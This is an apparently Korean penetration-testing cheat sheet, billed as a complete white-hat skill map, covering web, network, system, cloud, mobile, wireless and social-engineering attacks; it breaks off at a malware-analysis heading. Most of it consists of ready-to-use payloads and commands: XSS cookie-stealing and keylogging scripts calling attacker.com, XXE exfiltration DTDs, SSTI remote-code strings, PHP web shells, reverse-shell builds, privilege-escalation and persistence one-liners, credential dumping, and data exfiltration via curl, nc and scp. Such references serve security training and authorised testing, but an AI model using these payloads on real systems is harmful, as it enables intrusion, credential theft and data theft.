# 화이트해커 완전 스킬맵

> 모의해킹 전문가가 알아야 할 모든 기법과 스킬

---

# 목차

1. [웹 해킹](#1-웹-해킹)
2. [네트워크 해킹](#2-네트워크-해킹)
3. [시스템 해킹](#3-시스템-해킹)
4. [인증/세션 공격](#4-인증세션-공격)
5. [암호학 공격](#5-암호학-공격)
6. [클라우드 보안](#6-클라우드-보안)
7. [모바일 해킹](#7-모바일-해킹)
8. [무선 해킹](#8-무선-해킹)
9. [소셜 엔지니어링](#9-소셜-엔지니어링)
10. [리버싱/악성코드](#10-리버싱악성코드)
11. [포렌식](#11-포렌식)
12. [도구 총정리](#12-도구-총정리)

---

# 1. 웹 해킹

## 1.1 Injection 공격

### SQL Injection
```
분류:
├── In-band SQLi
│   ├── UNION-based: 결과를 직접 확인
│   └── Error-based: 에러 메시지로 정보 추출
├── Blind SQLi
│   ├── Boolean-based: 참/거짓 응답 차이
│   └── Time-based: 응답 시간 차이
└── Out-of-band SQLi
    └── DNS/HTTP로 데이터 전송

기법:
- 인증 우회: ' OR 1=1--
- 데이터 추출: UNION SELECT
- DB 구조 파악: information_schema
- 파일 읽기: LOAD_FILE()
- 파일 쓰기: INTO OUTFILE
- 명령 실행: xp_cmdshell (MSSQL)

DB별 문법:
- MySQL: -- , #, /*!*/
- PostgreSQL: --
- Oracle: --
- MSSQL: --

도구: SQLMap, Havij, jSQL
```

### NoSQL Injection
```
MongoDB:
{"username": {"$ne": ""}, "password": {"$ne": ""}}
{"username": {"$gt": ""}, "password": {"$gt": ""}}
{"username": {"$regex": "^a"}}

기법:
- 연산자 삽입: $ne, $gt, $lt, $regex
- JavaScript 삽입: $where
- 배열 주입: username[$ne]=
```

### Command Injection
```
페이로드:
; command
| command
|| command
& command
&& command
`command`
$(command)
%0a command

우회:
${IFS}  → 공백 대체
$() → 백틱 대체
\n → 줄바꿈
```

### LDAP Injection
```
*)(uid=*))(|(uid=*
admin)(&)
*)(objectClass=*
```

### XPath Injection
```
' or '1'='1
' or ''='
x' or name()='username' or 'x'='y
```

### Header Injection
```
Host: attacker.com
X-Forwarded-For: 127.0.0.1
X-Original-URL: /admin
X-Rewrite-URL: /admin
```

---

## 1.2 XSS (Cross-Site Scripting)

### 유형
```
Reflected XSS:
- URL → 응답 → 실행
- 피싱 링크 유포

Stored XSS:
- 입력 → DB 저장 → 페이지 로드 시 실행
- 게시판, 댓글, 프로필

DOM XSS:
- JavaScript가 DOM 조작
- 서버 거치지 않음
- location.hash, document.URL
```

### 페이로드
```html
<!-- 기본 -->
<script>alert(1)</script>
<script>alert(document.cookie)</script>

<!-- 이벤트 핸들러 -->
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<body onload=alert(1)>
<input onfocus=alert(1) autofocus>
<details open ontoggle=alert(1)>
<video><source onerror=alert(1)>
<iframe onload=alert(1)>
<object data="javascript:alert(1)">
<embed src="javascript:alert(1)">

<!-- 필터 우회 -->
<ScRiPt>alert(1)</ScRiPt>
<script>alert`1`</script>
<script>alert&lpar;1&rpar;</script>
<script>\u0061lert(1)</script>
<svg/onload=alert(1)>
<img src=x onerror="&#97;lert(1)">

<!-- 인코딩 -->
javascript:alert(1)
javascript&#58;alert(1)
&#106;avascript:alert(1)
data:text/html,<script>alert(1)</script>
data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==

<!-- WAF 우회 -->
<script>eval(atob('YWxlcnQoMSk='))</script>
<script>Function('alert(1)')()</script>
<script>[].constructor.constructor('alert(1)')()</script>
```

### 공격 시나리오
```javascript
// 쿠키 탈취
<script>
new Image().src='https://attacker.com/steal?c='+document.cookie;
</script>

// 키로거
<script>
document.onkeypress=e=>fetch('https://attacker.com/log?k='+e.key);
</script>

// 피싱 폼
<script>
document.body.innerHTML='<form action="https://attacker.com/phish" method="POST">Login:<input name="user"><input name="pass" type="password"><input type="submit"></form>';
</script>

// 세션 하이재킹
<script>
fetch('/api/user').then(r=>r.text()).then(d=>fetch('https://attacker.com/?d='+btoa(d)));
</script>
```

---

## 1.3 CSRF (Cross-Site Request Forgery)

### 기법
```html
<!-- GET 요청 -->
<img src="https://bank.com/transfer?to=attacker&amount=1000">

<!-- POST 요청 (자동 제출) -->
<form action="https://bank.com/transfer" method="POST" id="f">
  <input type="hidden" name="to" value="attacker">
  <input type="hidden" name="amount" value="1000">
</form>
<script>document.getElementById('f').submit();</script>

<!-- JSON 요청 -->
<form action="https://api.com/update" method="POST" enctype="text/plain">
  <input name='{"role":"admin","x":"' value='"}'>
</form>
```

### 우회 기법
```
Referer 우회:
- <meta name="referrer" content="no-referrer">
- data: URL 사용

Token 우회:
- 토큰 삭제 시도
- 다른 사용자 토큰 사용
- 토큰 예측
```

---

## 1.4 SSRF (Server-Side Request Forgery)

### 기본 공격
```
# 내부 서비스
http://127.0.0.1/admin
http://localhost:22
http://192.168.1.1

# 클라우드 메타데이터
http://169.254.169.254/latest/meta-data/         # AWS
http://169.254.169.254/metadata/v1/              # DigitalOcean
http://metadata.google.internal/                  # GCP
http://169.254.169.254/metadata/instance         # Azure
```

### 우회 기법
```
# IP 변환
127.0.0.1 = 2130706433 (10진수)
127.0.0.1 = 0x7f000001 (16진수)
127.0.0.1 = 0177.0.0.1 (8진수)
127.0.0.1 = 127.1
127.0.0.1 = [::1] (IPv6)

# DNS Rebinding
attacker.com → 처음엔 정상 IP, 이후 127.0.0.1

# URL 파싱 혼동
http://attacker.com@127.0.0.1
http://127.0.0.1#@attacker.com
http://127.0.0.1%23@attacker.com
http://127。0。0。1

# 프로토콜
file:///etc/passwd
dict://127.0.0.1:6379/INFO
gopher://127.0.0.1:6379/_*1%0d%0a$4%0d%0aINFO%0d%0a
```

---

## 1.5 XXE (XML External Entity)

### 기본 공격
```xml
<!-- 파일 읽기 -->
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<foo>&xxe;</foo>

<!-- SSRF -->
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://internal-server/">
]>
<foo>&xxe;</foo>

<!-- Blind XXE (OOB) -->
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % xxe SYSTEM "http://attacker.com/evil.dtd">
  %xxe;
]>
<foo></foo>

<!-- evil.dtd -->
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://attacker.com/?d=%file;'>">
%eval;
%exfil;
```

### 우회
```xml
<!-- 파라미터 엔티티 -->
<!ENTITY % xxe SYSTEM "file:///etc/passwd">

<!-- UTF-16 인코딩 -->
<?xml version="1.0" encoding="UTF-16"?>

<!-- XInclude -->
<foo xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include parse="text" href="file:///etc/passwd"/>
</foo>
```

---

## 1.6 Deserialization (역직렬화)

### Java
```java
// 취약한 코드
ObjectInputStream ois = new ObjectInputStream(userInput);
Object obj = ois.readObject();

// 공격 도구
ysoserial: java -jar ysoserial.jar CommonsCollections1 'id' | base64

// 탐지
- Content-Type: application/x-java-serialized-object
- Magic bytes: AC ED 00 05
- Base64: rO0AB
```

### PHP
```php
// 취약한 코드
unserialize($_GET['data']);

// 페이로드
O:8:"stdClass":1:{s:4:"test";s:4:"data";}

// 가젯 체인
PHPGGC: ./phpggc Laravel/RCE1 system id
```

### Python (Pickle)
```python
# 취약한 코드
pickle.loads(user_input)

# 페이로드
import pickle
import os
class Exploit:
    def __reduce__(self):
        return (os.system, ('id',))
pickle.dumps(Exploit())
```

### Node.js
```javascript
// 취약한 코드
node-serialize.unserialize(userInput)

// 페이로드
{"cmd":"_$$ND_FUNC$$_function(){require('child_process').exec('id')}()"}
```

---

## 1.7 SSTI (Server-Side Template Injection)

### 탐지
```
{{7*7}}          → 49
${7*7}           → 49
<%= 7*7 %>       → 49
#{7*7}           → 49
*{7*7}           → 49
{{config}}       → 설정 노출
```

### Jinja2 (Python)
```python
# 설정 노출
{{config.items()}}

# RCE
{{''.__class__.__mro__[1].__subclasses__()}}
{{''.__class__.__mro__[2].__subclasses__()[40]('/etc/passwd').read()}}
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}
{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}
```

### Twig (PHP)
```php
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
{{['id']|filter('system')}}
```

### Freemarker (Java)
```java
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
```

### ERB (Ruby)
```ruby
<%= system('id') %>
<%= `id` %>
```

---

## 1.8 파일 관련 취약점

### Path Traversal
```
../../../etc/passwd
..%2f..%2f..%2fetc/passwd
....//....//....//etc/passwd
..%252f..%252f..%252fetc/passwd
/etc/passwd%00.jpg
```

### LFI (Local File Inclusion)
```php
# 기본
?page=../../../etc/passwd
?page=/etc/passwd

# Null byte (PHP < 5.3)
?page=../../../etc/passwd%00

# Wrapper
?page=php://filter/convert.base64-encode/resource=config.php
?page=php://input  (POST로 코드 전송)
?page=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7Pz4=
?page=expect://id

# Log Poisoning
1. User-Agent에 <?php system($_GET['c']); ?> 삽입
2. ?page=/var/log/apache2/access.log&c=id
```

### RFI (Remote File Inclusion)
```php
?page=http://attacker.com/shell.txt
?page=\\attacker.com\share\shell.php
```

### File Upload
```
# 확장자 우회
shell.php.jpg
shell.pHp
shell.php5
shell.phtml
shell.php%00.jpg
shell.php%0a.jpg
shell.php/.

# Content-Type 우회
Content-Type: image/jpeg

# 매직 바이트
GIF89a<?php system($_GET['c']); ?>

# .htaccess 업로드
AddType application/x-httpd-php .jpg

# 웹쉘
<?php system($_GET['c']); ?>
<?php passthru($_GET['c']); ?>
<?php echo shell_exec($_GET['c']); ?>
<?= `$_GET[c]` ?>
```

---

## 1.9 접근 제어 취약점

### IDOR (Insecure Direct Object Reference)
```
GET /api/users/1001 → 내 정보
GET /api/users/1002 → 타인 정보

POST /api/delete
{"user_id": 1001} → {"user_id": 1002}

GET /download?file=report_1001.pdf
GET /download?file=report_1002.pdf
```

### 권한 상승
```
# 수평적: 같은 권한 다른 사용자
user1 → user2 데이터 접근

# 수직적: 낮은 권한 → 높은 권한
user → admin 기능 접근

# 기법
- 파라미터 변조: role=user → role=admin
- 강제 브라우징: /admin, /manager
- HTTP 메소드 변경: GET → PUT
- 헤더 추가: X-Original-URL: /admin
```

### 강제 브라우징
```
/admin
/administrator
/manager
/console
/dashboard
/.git
/.env
/config.php
/backup.zip
/db.sql
```

---

## 1.10 비즈니스 로직 취약점

### 레이스 컨디션
```
# 동시 요청으로 검증 우회
1. 잔액 확인 → 2. 출금 처리

# 도구
turbo-intruder (Burp 확장)

# 예시
- 쿠폰 중복 사용
- 잔액 초과 출금
- 재고 초과 구매
```

### 가격 조작
```
POST /checkout
price=100 → price=-100
price=100 → price=0.01
quantity=1 → quantity=-1
```

### 프로세스 우회
```
1. 장바구니 → 2. 결제 → 3. 확인
직접 3단계로 이동
```

### 2FA 우회
```
- 2FA 단계 건너뛰기
- 응답 조작: success=false → success=true
- 브루트포스: 000000-999999
- 이전 코드 재사용
- 다른 계정 코드 사용
```

---

## 1.11 클라이언트 사이드 취약점

### DOM Clobbering
```html
<img id="x" name="y" src="1">
<script>
  // window.x, document.y로 접근 가능
</script>
```

### Prototype Pollution
```javascript
// 취약한 병합 함수
merge({}, JSON.parse('{"__proto__":{"admin":true}}'))

// 결과
({}).admin === true
```

### Clickjacking
```html
<iframe src="https://target.com/delete" style="opacity:0">
</iframe>
<button style="position:absolute;top:0">Click me!</button>
```

### WebSocket 취약점
```javascript
// 크로스사이트 WebSocket 하이재킹
var ws = new WebSocket('wss://target.com/chat');
ws.onmessage = function(e) {
    fetch('https://attacker.com/?d='+e.data);
};
```

### Postmessage 취약점
```javascript
// Origin 검증 없음
window.addEventListener('message', function(e) {
    eval(e.data);  // 취약!
});
```

---

## 1.12 API 취약점

### REST API
```
# 메소드 변경
GET → PUT, DELETE, PATCH

# 버전 변경
/api/v2/users → /api/v1/users

# 파라미터 오염
/api/users?id=1&id=2
```

### GraphQL
```graphql
# Introspection
{__schema{types{name,fields{name}}}}

# 배치 쿼리
[{query: "..."}, {query: "..."}]

# 깊은 쿼리 (DoS)
{user{friends{friends{friends{...}}}}}
```

### JWT 공격
```
# 알고리즘 변경
{"alg":"none"} → 서명 제거

# 알고리즘 혼동
RS256 → HS256 (공개키를 비밀키로 사용)

# 약한 시크릿
hashcat -m 16500 jwt.txt wordlist.txt

# kid 인젝션
{"kid":"../../dev/null"}
{"kid":"; ls"}
```

---

# 2. 네트워크 해킹

## 2.1 정보 수집

### 패시브
```bash
# WHOIS
whois target.com

# DNS
dig target.com ANY
dig axfr @ns.target.com target.com  # Zone Transfer
host -t mx target.com
nslookup -type=any target.com

# 검색 엔진
site:target.com
site:target.com filetype:pdf
site:target.com inurl:admin
"target.com" password

# Shodan
shodan search hostname:target.com
shodan search 'apache port:8080'
```

### 액티브
```bash
# 호스트 발견
nmap -sn 192.168.1.0/24
netdiscover -r 192.168.1.0/24
arp-scan -l

# 포트 스캔
nmap -sS -p- target.com           # TCP SYN
nmap -sU -p 53,161,500 target.com # UDP
nmap -sV -sC target.com           # 서비스/스크립트
nmap -O target.com                # OS 탐지

# 취약점 스캔
nmap --script vuln target.com
nmap --script http-vuln* target.com
```

---

## 2.2 스니핑

### ARP Spoofing
```bash
# 공격
arpspoof -i eth0 -t 192.168.1.100 192.168.1.1
arpspoof -i eth0 -t 192.168.1.1 192.168.1.100

# IP 포워딩
echo 1 > /proc/sys/net/ipv4/ip_forward

# 도구
ettercap -T -M arp:remote /192.168.1.100// /192.168.1.1//
bettercap
```

### 패킷 캡처
```bash
# tcpdump
tcpdump -i eth0 -w capture.pcap
tcpdump -i eth0 host 192.168.1.100
tcpdump -i eth0 port 80

# Wireshark 필터
http.request.method == "POST"
tcp.port == 443
ip.addr == 192.168.1.100
```

### SSL Strip
```bash
# HTTPS → HTTP 다운그레이드
sslstrip -l 8080
iptables -t nat -A PREROUTING -p tcp --dport 80 -j REDIRECT --to-port 8080
```

---

## 2.3 서비스 공격

### FTP (21)
```bash
# 익명 로그인
ftp target.com
> anonymous / anonymous

# 브루트포스
hydra -l admin -P passwords.txt ftp://target.com
```

### SSH (22)
```bash
# 브루트포스
hydra -l root -P passwords.txt ssh://target.com
medusa -h target.com -u root -P passwords.txt -M ssh

# 키 기반 공격
ssh -i id_rsa user@target.com
```

### SMTP (25)
```bash
# 사용자 열거
smtp-user-enum -M VRFY -U users.txt -t target.com

# 릴레이 테스트
nmap --script smtp-open-relay target.com
```

### DNS (53)
```bash
# Zone Transfer
dig axfr @ns.target.com target.com
host -l target.com ns.target.com

# DNS 캐시 포이즈닝
dnsspoof -i eth0 -f hosts.txt
```

### SMB (445)
```bash
# Null 세션
smbclient -L //target.com -N
rpcclient -U "" target.com

# 공유 열거
smbmap -H target.com
enum4linux target.com

# 취약점
nmap --script smb-vuln* target.com
# EternalBlue (MS17-010)
```

### SNMP (161)
```bash
# 커뮤니티 스트링
onesixtyone -c community.txt target.com
snmpwalk -v2c -c public target.com
```

### RDP (3389)
```bash
# 브루트포스
hydra -l admin -P passwords.txt rdp://target.com

# BlueKeep 체크
nmap --script rdp-vuln-ms12-020 target.com
```

---

## 2.4 MITM 공격

### DNS Spoofing
```bash
# ettercap
ettercap -T -M arp:remote -P dns_spoof /target// /gateway//

# dnschef
dnschef --fakeip=attacker_ip --interface=eth0
```

### SSL/TLS 공격
```
- SSL Strip: HTTPS → HTTP
- HSTS Bypass: sslstrip2 + dns2proxy
- 인증서 위조: mitmproxy, Burp
```

---

## 2.5 DoS/DDoS (이론만)

```
# 유형
- Volumetric: UDP Flood, ICMP Flood
- Protocol: SYN Flood, Ping of Death
- Application: HTTP Flood, Slowloris

# 방어
- Rate Limiting
- SYN Cookies
- CDN/WAF
- Anycast
```

---

# 3. 시스템 해킹

## 3.1 Linux

### 정보 수집
```bash
# 시스템 정보
uname -a
cat /etc/issue
cat /etc/*release*
hostname

# 사용자 정보
id
whoami
cat /etc/passwd
cat /etc/shadow  # root만
cat /etc/group
last

# 네트워크
ifconfig / ip addr
netstat -tulpn
ss -tulpn
cat /etc/hosts
route

# 프로세스
ps aux
top

# 크론잡
cat /etc/crontab
ls -la /etc/cron.*
crontab -l
```

### 권한 상승

**SUID/SGID:**
```bash
# SUID 찾기
find / -perm -4000 2>/dev/null
find / -perm -u=s 2>/dev/null

# SGID 찾기
find / -perm -2000 2>/dev/null

# GTFOBins 참고
# https://gtfobins.github.io/

# 예시: find
find . -exec /bin/sh -p \;

# 예시: vim
vim -c ':!/bin/sh'

# 예시: nmap (old)
nmap --interactive
!sh
```

**sudo:**
```bash
# 권한 확인
sudo -l

# 모든 명령
sudo su

# 특정 명령 악용
sudo vim -c ':!/bin/sh'
sudo awk 'BEGIN {system("/bin/sh")}'
sudo find /tmp -exec /bin/sh \;
sudo python -c 'import os; os.system("/bin/sh")'
```

**Cron:**
```bash
# 월드 라이터블 스크립트
ls -la /etc/cron.d/
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' >> /path/to/script.sh

# PATH 하이재킹
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > /tmp/command
chmod +x /tmp/command
# cron이 PATH에서 /tmp 먼저 검색하면 실행됨
```

**커널 익스플로잇:**
```bash
# 커널 버전 확인
uname -r

# 익스플로잇 검색
searchsploit linux kernel ubuntu local privilege escalation

# 유명 익스플로잇
- Dirty COW (CVE-2016-5195)
- Dirty Pipe (CVE-2022-0847)
- PwnKit (CVE-2021-4034)
```

**기타:**
```bash
# 민감 파일
cat ~/.bash_history
cat ~/.ssh/id_rsa
cat /etc/shadow
cat /var/log/auth.log

# 쓰기 가능 /etc/passwd
openssl passwd -1 -salt xyz password123
echo 'hacker:$1$xyz$hash:0:0::/root:/bin/bash' >> /etc/passwd

# 환경 변수
export PATH=/tmp:$PATH

# 라이브러리 하이재킹
ldd /usr/bin/program  # 의존성 확인
# LD_PRELOAD, LD_LIBRARY_PATH 악용
```

---

## 3.2 Windows

### 정보 수집
```cmd
:: 시스템 정보
systeminfo
hostname
whoami /all
net user
net localgroup administrators

:: 네트워크
ipconfig /all
netstat -ano
route print
arp -a

:: 프로세스
tasklist
wmic process list

:: 서비스
sc query
wmic service list

:: 패치
wmic qfe list
```

### 권한 상승

**서비스:**
```cmd
:: 쓰기 가능 서비스 경로
accesschk.exe -uwcqv "Authenticated Users" *
sc qc servicename

:: Unquoted Service Path
C:\Program Files\Some Service\service.exe
→ C:\Program.exe 생성

:: 서비스 바이너리 교체
msfvenom -p windows/shell_reverse_tcp LHOST=ip LPORT=port -f exe > service.exe
sc stop service
copy service.exe "C:\path\to\service.exe"
sc start service
```

**레지스트리:**
```cmd
:: AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated

:: 악용
msfvenom -p windows/shell_reverse_tcp -f msi > shell.msi
msiexec /quiet /qn /i shell.msi
```

**토큰:**
```cmd
:: SeImpersonatePrivilege
whoami /priv
:: JuicyPotato, PrintSpoofer, RoguePotato

:: 예시: PrintSpoofer
PrintSpoofer.exe -i -c cmd
```

**자격증명:**
```cmd
:: 메모리에서 추출
mimikatz.exe
sekurlsa::logonpasswords

:: SAM 파일
reg save HKLM\SAM sam
reg save HKLM\SYSTEM system
samdump2 system sam

:: 저장된 자격증명
cmdkey /list
dir C:\Users\username\AppData\Local\Microsoft\Credentials\
```

**커널 익스플로잇:**
```
- MS08-067 (Conficker)
- MS17-010 (EternalBlue)
- CVE-2020-0787 (BITS)
- PrintNightmare (CVE-2021-34527)
```

---

## 3.3 Post-Exploitation

### 지속성 (Persistence)
```bash
# Linux
# 크론잡
echo "* * * * * /tmp/shell.sh" >> /etc/crontab

# SSH 키
echo "ssh-rsa AAA..." >> ~/.ssh/authorized_keys

# .bashrc
echo "/tmp/shell.sh" >> ~/.bashrc

# 서비스
# systemd 유닛 파일 생성

# Windows
:: 레지스트리 Run
reg add HKLM\Software\Microsoft\Windows\CurrentVersion\Run /v shell /t REG_SZ /d "C:\shell.exe"

:: Scheduled Task
schtasks /create /tn "shell" /tr "C:\shell.exe" /sc onlogon

:: WMI
wmic /namespace:\\root\subscription PATH __EventFilter CREATE Name="shell", EventNameSpace="root\cimv2"...
```

### 횡적 이동 (Lateral Movement)
```bash
# Pass the Hash
pth-winexe -U admin%hash //target cmd.exe
crackmapexec smb target -u admin -H hash

# Pass the Ticket
mimikatz: kerberos::ptt ticket.kirbi

# PsExec
psexec.py domain/user:pass@target
psexec.exe \\target -u admin -p pass cmd

# WMI
wmiexec.py domain/user:pass@target

# WinRM
evil-winrm -i target -u admin -p pass

# RDP
xfreerdp /u:admin /p:pass /v:target
```

### 데이터 유출
```bash
# 압축
tar czf data.tar.gz /path/to/data
zip -r data.zip /path/to/data

# 인코딩
base64 data.tar.gz > data.b64

# 전송
curl -X POST -d @data.b64 https://attacker.com/exfil
scp data.tar.gz attacker@attacker.com:/tmp/
nc attacker.com 4444 < data.tar.gz
```

---

# 4. 인증/세션 공격

## 4.1 비밀번호 공격

### 온라인 브루트포스
```bash
# Hydra
hydra -l admin -P passwords.txt target.com http-post-form "/login:user=^USER^&pass=^PASS^:Invalid"
hydra -l admin -P passwords.txt ssh://target.com
hydra -l admin -P passwords.txt ftp://target.com
hydra -l admin -P passwords.txt rdp://target.com

# Medusa
medusa -h target.com -u admin -P passwords.txt -M ssh

# Ncrack
ncrack -U users.txt -P passwords.txt target.com:22
```

### 오프라인 크랙
```bash
# John the Ripper
john --wordlist=wordlist.txt hashes.txt
john --format=raw-md5 --wordlist=wordlist.txt hashes.txt
john --show hashes.txt

# Hashcat
hashcat -m 0 hashes.txt wordlist.txt      # MD5
hashcat -m 100 hashes.txt wordlist.txt    # SHA1
hashcat -m 1000 hashes.txt wordlist.txt   # NTLM
hashcat -m 1800 hashes.txt wordlist.txt   # sha512crypt
hashcat -m 3200 hashes.txt wordlist.txt   # bcrypt

# 규칙 적용
hashcat -m 0 hashes.txt wordlist.txt -r rules/best64.rule

# 해시 식별
hash-identifier
hashid hash.txt
```

### 해시 유형
```
MD5:        32자 hex (a-f, 0-9)
SHA1:       40자 hex
SHA256:     64자 hex
SHA512:     128자 hex
NTLM:       32자 hex
bcrypt:     $2a$, $2b$, $2y$
sha512crypt: $6$
```

---

## 4.2 세션 공격

### 세션 고정 (Session Fixation)
```
1. 공격자가 세션 ID 획득: SESSIONID=abc123
2. 피해자에게 강제: <a href="https://target.com?SESSIONID=abc123">
3. 피해자 로그인
4. 공격자가 동일 세션으로 접근
```

### 세션 하이재킹
```
# XSS로 쿠키 탈취
<script>new Image().src='https://attacker.com/?c='+document.cookie</script>

# 네트워크 스니핑
# MITM으로 세션 쿠키 캡처
```

### 세션 예측
```
# 취약한 세션 ID
SESSIONID=1, 2, 3, 4...
SESSIONID=user_timestamp
SESSIONID=md5(username)
```

---

## 4.3 JWT 공격

```
# 구조
Header.Payload.Signature
Base64(Header).Base64(Payload).Signature

# 알고리즘 none
{"alg":"none","typ":"JWT"}
# 서명 부분 제거

# 알고리즘 혼동
RS256 → HS256
# 공개키를 비밀키로 사용

# 키 크랙
hashcat -m 16500 jwt.txt wordlist.txt
jwt-cracker token

# kid 인젝션
{"alg":"HS256","kid":"../../dev/null"}
# 빈 파일로 서명

# jku/x5u 스푸핑
{"alg":"RS256","jku":"https://attacker.com/jwks.json"}
```

---

## 4.4 OAuth 취약점

```
# Redirect URI 조작
redirect_uri=https://attacker.com

# State 미검증
CSRF로 계정 연결

# Scope 상승
scope=read → scope=read write admin

# Token 노출
URL fragment에 토큰 노출
Referer 헤더로 유출
```

---

## 4.5 SSO/SAML 취약점

```
# SAML Signature 우회
# 서명 제거 또는 무효화

# XXE in SAML
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>

# Comment Injection
user<!--comment-->@domain.com

# Response 조작
NameID 변경으로 다른 사용자 인증
```

---

# 5. 암호학 공격

## 5.1 해시 공격

```
# 레인보우 테이블
미리 계산된 해시 DB 검색

# 솔트 우회
솔트 알면 새 레인보우 테이블 생성

# 길이 확장 공격 (Length Extension)
MD5, SHA1, SHA256 취약
HMAC은 안전
```

## 5.2 암호화 공격

### 패딩 오라클
```
# CBC 모드
# 복호화 시 패딩 에러 메시지 차이로 평문 추출
# POODLE, BEAST

# 도구
padbuster
```

### ECB 패턴 분석
```
# 동일 평문 → 동일 암호문
# 블록 순서 변경 가능
# 블록 교체 공격
```

### IV 재사용
```
# 스트림 암호
C1 = P1 XOR Key
C2 = P2 XOR Key
C1 XOR C2 = P1 XOR P2
```

## 5.3 인증서/TLS 공격

```
# 만료된 인증서
# 잘못된 CN/SAN
# 약한 암호화 (RC4, DES)
# BEAST, CRIME, BREACH
# Heartbleed (CVE-2014-0160)
```

---

# 6. 클라우드 보안

## 6.1 AWS

### 정보 수집
```bash
# 공개 S3 버킷
aws s3 ls s3://bucket-name --no-sign-request

# 메타데이터
curl http://169.254.169.254/latest/meta-data/
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/

# 자격증명 획득 시
aws configure
aws sts get-caller-identity
```

### 주요 취약점
```
- S3 버킷 공개 설정
- IAM 과도한 권한
- 보안 그룹 0.0.0.0/0
- 하드코딩된 자격증명
- Lambda 환경변수 노출
- EBS 스냅샷 공개
```

### 도구
```
# ScoutSuite
scout aws

# Prowler
./prowler -M csv

# CloudMapper
python cloudmapper.py collect --account my_account
```

## 6.2 Azure

```bash
# 메타데이터
curl -H "Metadata:true" "http://169.254.169.254/metadata/instance?api-version=2021-02-01"

# 도구
azurehound
stormspotter
```

## 6.3 GCP

```bash
# 메타데이터
curl -H "Metadata-Flavor: Google" http://metadata.google.internal/computeMetadata/v1/

# 도구
gcphound
```

## 6.4 Kubernetes

```bash
# API 서버
curl -k https://kubernetes.default.svc/api/

# 서비스 계정 토큰
cat /var/run/secrets/kubernetes.io/serviceaccount/token

# 도구
kube-hunter
kubeaudit
```

---

# 7. 모바일 해킹

## 7.1 Android

### 정적 분석
```bash
# APK 디컴파일
apktool d app.apk
jadx app.apk

# 분석 포인트
- AndroidManifest.xml (권한, 컴포넌트)
- strings.xml (하드코딩 값)
- 소스코드 (API 키, 비밀번호)
- assets/ (설정 파일)
```

### 동적 분석
```bash
# 프록시 설정
adb shell settings put global http_proxy ip:port

# 인증서 설치
adb push burp.cer /sdcard/
# 설정 → 보안 → 인증서 설치

# Frida 후킹
frida -U -f com.app.name -l script.js

# SSL Pinning 우회
objection -g com.app.name explore
android sslpinning disable
```

### 취약점
```
- 안전하지 않은 데이터 저장 (SharedPreferences, SQLite)
- 하드코딩된 비밀
- 취약한 암호화
- 루트 탐지 우회
- SSL Pinning 우회
- 컴포넌트 노출 (exported=true)
- 딥링크 취약점
```

## 7.2 iOS

### 정적 분석
```bash
# IPA 추출
frida-ios-dump -u -p port -P password

# 디컴파일
class-dump app.decrypted
otool -L app
strings app
```

### 동적 분석
```bash
# Frida
frida -U -f com.app.name -l script.js

# SSL Pinning 우회
objection -g com.app.name explore
ios sslpinning disable
```

### 취약점
```
- Keychain 불안전 사용
- 하드코딩된 비밀
- 탈옥 탐지 우회
- URL Scheme 취약점
- 로컬 인증 우회
```

---

# 8. 무선 해킹

## 8.1 WiFi

### 정보 수집
```bash
# 모니터 모드
airmon-ng start wlan0

# 네트워크 스캔
airodump-ng wlan0mon
airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w capture wlan0mon
```

### WEP 크랙
```bash
# 패킷 수집 + 크랙
airodump-ng -c 6 --bssid MAC -w wep wlan0mon
aireplay-ng -3 -b MAC wlan0mon  # ARP 리플레이
aircrack-ng wep-01.cap
```

### WPA/WPA2 크랙
```bash
# 핸드셰이크 캡처
airodump-ng -c 6 --bssid MAC -w wpa wlan0mon
aireplay-ng -0 1 -a MAC wlan0mon  # Deauth

# 크랙
aircrack-ng -w wordlist.txt wpa-01.cap
hashcat -m 22000 wpa.hccapx wordlist.txt
```

### Evil Twin
```bash
# 가짜 AP 생성
hostapd-wpe hostapd.conf

# 자격증명 수집
```

---

## 8.2 Bluetooth

```bash
# 스캔
hcitool scan
bluetoothctl
scan on

# 공격
- BlueBorne
- KNOB Attack
- Bluesnarfing
```

---

# 9. 소셜 엔지니어링

## 9.1 피싱

### 이메일 피싱
```
- 도메인 스푸핑 (SPF, DKIM, DMARC 우회)
- 유사 도메인 (g00gle.com)
- HTML 스푸핑
- 첨부파일 악성코드
```

### 피싱 페이지
```bash
# gophish
./gophish

# SocialFish
python3 SocialFish.py

# evilginx2 (2FA 우회)
./evilginx2
```

## 9.2 클라이언트 사이드 공격

### Office 매크로
```vb
Sub AutoOpen()
    Shell "powershell -e JABjAGwAaQBlAG4AdA..."
End Sub
```

### HTA
```html
<html><head>
<script language="VBScript">
Set objShell = CreateObject("WScript.Shell")
objShell.Run "powershell -e ..."
</script>
</head></html>
```

### USB 공격
```
- Rubber Ducky
- BadUSB
- 자동실행 악성코드
```

---

# 10. 리버싱/악성코드

## 10.1 리버스 엔지니어링

### 정적 분석
```bash
# 파일 정보
file binary
strings binary
objdump -d binary
readelf -a binary

# 디스어셈블러
- IDA Pro
- Ghidra
- Binary Ninja
- Radare2
```

### 동적 분석
```bash
# 디버거
gdb binary
x64dbg (Windows)
ollydbg (Windows)

# 시스템 콜 추적
strace binary
ltrace binary
```

## 10.2 악성코드 분석

### 샌드박스
```
- Cuckoo Sandbox
